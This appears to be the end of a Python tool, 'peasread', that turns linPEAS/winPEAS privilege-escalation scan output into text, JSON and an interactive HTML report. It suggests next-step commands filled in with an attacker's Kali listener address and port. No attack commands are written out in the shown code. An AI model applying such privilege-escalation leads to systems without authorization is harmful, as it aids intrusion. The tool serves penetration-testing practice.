button{{background:var(--card);color:var(--fg);border:1px solid var(--line);border-radius:6px;padding:6px 10px;cursor:pointer;font:inherit}}
button:hover{{border-color:var(--mut)}}
.top ol{{margin:0;padding-left:22px}} .top li{{margin:6px 0}}
.path{{color:var(--mut);font-size:12.5px}} .find,.ln,code{{font:12.5px/1.45 ui-monospace,Menlo,Consolas,monospace}}
.find{{white-space:pre-wrap;word-break:break-word;color:#b9c0cc}}
details{{border:1px solid var(--line);border-radius:6px;margin:6px 0;background:var(--card)}}
details details{{margin:6px 0 6px 10px;background:transparent}}
summary{{cursor:pointer;padding:6px 10px;font-weight:600}}
.bd{{padding:2px 10px 8px}}
.ln{{white-space:pre-wrap;word-break:break-word;padding:1px 0}}
.ln.hit{{background:rgba(255,80,80,.06)}}
.tag{{display:inline-block;font:700 10.5px/1 system-ui;padding:3px 6px;border-radius:9px;margin:0 6px 0 4px;vertical-align:1px}}
.high{{color:#d8afff}} .t95{{background:var(--y);color:var(--yr)}} .tred{{background:#5c1f1f;color:#ffb4b4}}
.crit{{background:var(--y);color:var(--yr);font-weight:700}}
.red{{color:#ff5f5f}} .green{{color:#5fd37a}} .yellow{{color:#ffd166}} .blue{{color:#6ea8ff}}
.magenta{{color:#e27ad6}} .cyan{{color:#4fd6e0}} .grey,.white{{color:#c9ced6}} .dark{{color:#6b7380}}
.infos{{margin-top:6px;font-size:12px}} .infos a{{color:var(--mut)}}
.lead{{border:1px solid var(--line);border-left:4px solid var(--c);border-radius:8px;background:var(--card);padding:8px 12px 10px;margin:8px 0}}
.lead.quick{{border-left-color:var(--q)}}
.lead header{{display:flex;justify-content:space-between;gap:12px;align-items:center;margin-bottom:4px}}
.lead label{{cursor:pointer;font-size:15px}} .lead .n{{color:var(--mut);margin:0 8px 0 6px}}
.tier{{font:700 11px/1 system-ui;padding:4px 8px;border-radius:10px;white-space:nowrap;background:#3a3112;color:var(--c)}}
.quick .tier{{background:#12351f;color:var(--q)}}
.lead.off{{opacity:.4}} .lead.off b{{text-decoration:line-through}}
.cmd{{display:flex;gap:8px;align-items:flex-start;background:#0a0c10;border:1px solid var(--line);border-radius:6px;padding:5px 8px;margin:5px 0}}
.cmd code{{flex:1;color:var(--cmd);white-space:pre-wrap;word-break:break-all}}
.pr{{color:var(--mut);font:12.5px/1.45 ui-monospace,Menlo,Consolas,monospace;min-width:44px}}
.cp{{padding:1px 8px;font-size:12px}} .cp.did{{color:var(--q);border-color:var(--q)}}
.say{{color:var(--mut);font-size:13px;margin:3px 0 3px 2px}}
.ok{{color:#9fe8b7;font-size:13px;margin-top:6px}} .alt{{color:#ffdf9a;font-size:13px}}
.keep{{border:1px solid var(--line);border-radius:8px;padding:2px 14px 10px;margin:14px 0}}
.stuck .bd{{padding:2px 14px 10px}}
.pt{{margin:8px 0;font-size:13.5px}}
.kern{{color:var(--mut);font-size:13px;margin:10px 0}} .tb{{color:var(--mut);font-size:13px;border-left:3px solid var(--line);padding-left:10px}}
.gone{{display:none!important}}
footer{{margin-top:24px;color:var(--mut);font-size:12px}}
</style></head><body>
<h1>peasread &middot; {name}</h1>
<div class="meta">{who}</div>
<div class="meta">captured {modified} ({age} ago) &middot; Kali {lhost}:{lport} in the commands &middot; {sections} sections &middot; {lines} lines &middot; {enc}</div>
{warn}
<div class="verdict">{verdict}</div>
<p class="tb">{timebox}</p>
<div class="bar">
<input id="q" type="search" placeholder="Filter the full output ( / ) - password, writable, sudo, SeImpersonate&hellip;" aria-label="Filter lines">
<button data-a="hits">Color flags only</button><button data-a="open">Expand all</button><button data-a="close">Collapse all</button>
</div>
<section class="first"><h2>What to do next</h2>
{first}
</section>
{keep}
{kern}
<details class="stuck"><summary>If you are stuck: what PEAS does not do for you</summary><div class="bd">{stuck}</div></details>
{high}
<details class="top"><summary>PEAS color flags ({ncrit}&times;95%, {nred}&times;RED) &mdash; unverified, mostly noise</summary><ol>
{top}
</ol></details>
<h2>Full output</h2>
<main>
{body}
</main>
<footer>peasread {version} &middot; {file} &middot; {fmt} &middot; offline report, no external resources</footer>
<script>
(function(){{
var D=document,lines=[].slice.call(D.querySelectorAll('.ln')),dets=[].slice.call(D.querySelectorAll('main details'));
function up(el){{for(var p=el.parentElement;p;p=p.parentElement)if(p.tagName==='DETAILS')p.open=true}}
function show(fn){{dets.forEach(function(d){{d.classList.remove('gone')}});
 lines.forEach(function(l){{var ok=fn(l);l.classList.toggle('gone',!ok);if(ok)up(l)}});
 dets.slice().reverse().forEach(function(d){{var any=d.querySelector('.ln:not(.gone)');if(!any)d.classList.add('gone')}})}}
function reset(){{lines.forEach(function(l){{l.classList.remove('gone')}});dets.forEach(function(d){{d.classList.remove('gone')}})}}
var q=D.getElementById('q'),hitsOnly=false;
q.addEventListener('input',function(){{var v=q.value.toLowerCase().trim();hitsOnly=false;
 if(!v){{reset();return}} show(function(l){{return l.textContent.toLowerCase().indexOf(v)>-1}})}});
D.addEventListener('keydown',function(e){{if(e.key==='/'&&D.activeElement!==q){{e.preventDefault();q.focus()}}}});
D.querySelector('.bar').addEventListener('click',function(e){{var a=e.target.getAttribute('data-a');if(!a)return;
 if(a==='open')dets.forEach(function(d){{d.open=true}});
 if(a==='close')dets.forEach(function(d){{d.open=false}});
 if(a==='hits'){{hitsOnly=!hitsOnly;q.value='';if(hitsOnly)show(function(l){{return l.classList.contains('hit')}});else reset()}}}});
[].forEach.call(D.querySelectorAll('.top a'),function(a){{a.addEventListener('click',function(){{
 var t=D.getElementById(a.getAttribute('href').slice(1));if(t){{t.open=true;up(t)}}}})}});
function copy(text,btn){{function ok(){{btn.textContent='copied';btn.classList.add('did');
  setTimeout(function(){{btn.textContent='copy';btn.classList.remove('did')}},1200)}}
 function old(){{var t=D.createElement('textarea');t.value=text;D.body.appendChild(t);t.select();
  try{{D.execCommand('copy');ok()}}catch(e){{}}D.body.removeChild(t)}}
 if(navigator.clipboard&&window.isSecureContext)navigator.clipboard.writeText(text).then(ok,old);else old()}}
D.addEventListener('click',function(e){{if(e.target.classList.contains('cp'))
 copy(e.target.parentElement.querySelector('code').textContent,e.target)}});
var key='peasread:'+D.title+':';
[].forEach.call(D.querySelectorAll('.lead'),function(card){{var box=card.querySelector('.done'),k=key+card.getAttribute('data-k');
 try{{if(localStorage.getItem(k)){{box.checked=true;card.classList.add('off')}}}}catch(e){{}}
 box.addEventListener('change',function(){{card.classList.toggle('off',box.checked);
  try{{if(box.checked)localStorage.setItem(k,'1');else localStorage.removeItem(k)}}catch(e){{}}}})}});
}})();
</script>
</body></html>
"""


# --------------------------------------------------------------------- CLI
def main(argv=None):
    ap = argparse.ArgumentParser(
        prog='peasread',
        description='Read linPEAS / winPEAS output: what to do next with the commands, then clean text, JSON and an offline HTML report.')
    ap.add_argument('capture', help='saved PEAS output (any encoding)')
    ap.add_argument('-o', '--outdir', help='where to write reports (default: next to the capture)')
    ap.add_argument('--top', type=int, default=0, help='preview this many [RED] color flags in source order (default 0: section counts only)')
    ap.add_argument('--lhost', help='Kali address to put in the commands (default: the tun0 address)')
    ap.add_argument('--lport', type=int, default=443, help='listener port to put in the commands (default 443)')
    ap.add_argument('--no-text', action='store_true', help="don't write .clean.txt")
    ap.add_argument('--no-json', action='store_true', help="don't write .json")
    ap.add_argument('--no-html', action='store_true', help="don't write .html")
    ap.add_argument('-q', '--quiet', action='store_true', help='only print the files written')
    ap.add_argument('-V', '--version', action='version', version='peasread ' + __version__)
    a = ap.parse_args(argv)

    try:
        text, encoding = read_text(a.capture)
    except OSError as e:
        print('peasread: %s' % e, file=sys.stderr)
        return 1
    text, restored = restore_lost_escapes(text)
    tree, stats = parse(text)
    crit, red = triage(tree, stats)
    leads, cve, notes = find_leads(tree)
    ctx = find_context(tree)
    ctx['lhost'] = a.lhost or detect_lhost()
    ctx['lport'] = a.lport
    mtime = os.path.getmtime(a.capture)
    secs = max(0, datetime.now().timestamp() - mtime)
    age = ('%d days' % (secs // 86400) if secs >= 172800 else '%d h' % (secs // 3600) if secs >= 7200
           else '%d min' % (secs // 60))

    outdir = a.outdir or os.path.dirname(os.path.abspath(a.capture))
    os.makedirs(outdir, exist_ok=True)
    stem = os.path.splitext(os.path.basename(a.capture))[0]
    base = os.path.join(outdir, stem)
    meta = {
        'input': a.capture, 'name_in': os.path.basename(a.capture),
        'modified': datetime.fromtimestamp(mtime).astimezone().strftime('%Y-%m-%d %H:%M %Z'),
        'age': age, 'stale': secs > 12 * 3600, 'ctx': ctx,
        'name': stem + '.clean.txt', 'tool': detect_tool(text),
        'format': describe_format(stats), 'encoding': encoding,
        'sections': count_sections(tree.root), 'lines': stats['lines'],
        'colored': stats['colored'], 'warnings': warnings_for(stats, restored),
        'leads': leads, 'cve': cve, 'notes': notes,
        'cve_refs': sorted({i for path, e in crit + red
                            for i in CVE_ID.findall(' '.join((*path, e['clean_text'])))}),
    }
    meta['brief'] = brief = build_brief(meta)
    written = []
    src = os.path.abspath(a.capture)
    if not a.no_text:
        p = base + '.clean.txt'
        if os.path.abspath(p) != src:
            write_text(p, meta, tree, crit, red)
            written.append((p, 'read / grep it'))
    if not a.no_json:
        p = base + '.json'
        if os.path.abspath(p) != src:
            with open(p, 'w', encoding='utf-8') as f:
                json.dump(tree.root, f, ensure_ascii=False)
            written.append((p, 'upstream schema - official json2html still renders it'))
    if not a.no_html:
        p = base + '.html'
        if os.path.abspath(p) != src:
            write_html(p, meta, tree, crit, red)
            written.append((p, 'offline report - xdg-open it'))

    if a.quiet:
        for p, _ in written:
            print(p)
        return 0

    on = sys.stdout.isatty() and 'NO_COLOR' not in os.environ
    cols = shutil.get_terminal_size().columns
    print('%s  %s' % (_c('1', 'peasread ' + __version__, on), a.capture))
    print('  ' + ' | '.join(brief['who']))
    stamp = '  captured %s (%s ago)' % (meta['modified'], age)
    print(_c('1;33', stamp + ' - OLD: is this the box you are on?', on) if meta['stale'] else stamp)
    if ctx['lhost']:
        print(_c('2', '  commands use Kali %s:%s (tun0); change with --lhost / --lport' % (ctx['lhost'], ctx['lport']), on))
    else:
        print(_c('33', '  no tun0 address found: replace <KALI_IP> in the commands, or pass --lhost', on))
    for warning in meta['warnings']:
        print(_c('1;33', '  ! ' + warning, on))
    print()
    print(_c('1', '  ' + verdict(brief).upper(), on))
    rows = brief_lines(brief, width=max(40, cols - 14), cap=3)
    if not brief['quick']:
        rows += stuck_lines(brief)
    print('\n'.join(render_rows(rows, on, cols)))
    other = other_crit(meta, crit, red)
    if other:
        print('\n' + _c('1;95', ' OTHER LINES PEAS MARKED 95%', on))
        for path, entry in other[:8]:
            line = entry['clean_text'].strip()
            print('  %s %s' % (_c('1;95', '[95%]', on), _c('2', fmt_path(path), on)))
            print('        ' + (line if len(line) <= cols - 10 else line[:max(20, cols - 13)] + '...'))
        if len(other) > 8:
            print(_c('2', '        +%d more in the report' % (len(other) - 8), on))
    print()
    import textwrap
    print(_c('2', textwrap.fill(TIMEBOX, width=max(40, min(cols, 110) - 2), initial_indent='  ', subsequent_indent='  '), on))
    if brief['quick']:
        print(_c('2', '  Stuck later? The "if you are stuck" checklist is in the HTML and text reports.', on))
    if written:
        print()
        names = {'.html': 'click-to-copy commands, tick off leads, filter the raw output', '.txt': 'same brief + every line, for grep',
                 '.json': 'upstream schema'}
        for path, _ in reversed(written):
            ext = os.path.splitext(path)[1]
            print('  %-5s  %s  %s' % (ext[1:].upper(), path, _c('2', names.get(ext, ''), on)))
    if red and a.top <= 0:
        print(_c('2', '  %d [RED] lines not shown (mostly noise): --top 30 previews them, or "Color flags only" in the HTML'
                 % len(red), on))
    if red:
        shown = red[:max(a.top, 0)]
        if shown:
            print()
            print(_c('1', ' RED PREVIEW', on) + _c('2', '   first %d of %d; source order, not priority' %
                                                (len(shown), len(red)), on))
            width = max(16, shutil.get_terminal_size().columns - 11)
            last_path = None
            for path, e in shown:
                if path != last_path:
                    print('  %s' % _c('2', fmt_path(path), on))
                    last_path = path
                line = ' '.join(e['clean_text'].strip().split())
                if len(line) > width:
                    line = line[:width - 3] + '...'
                print('    %s %s' % (_c('1;31', '[RED]', on), line))
    return 0


if __name__ == '__main__':
    sys.exit(main())
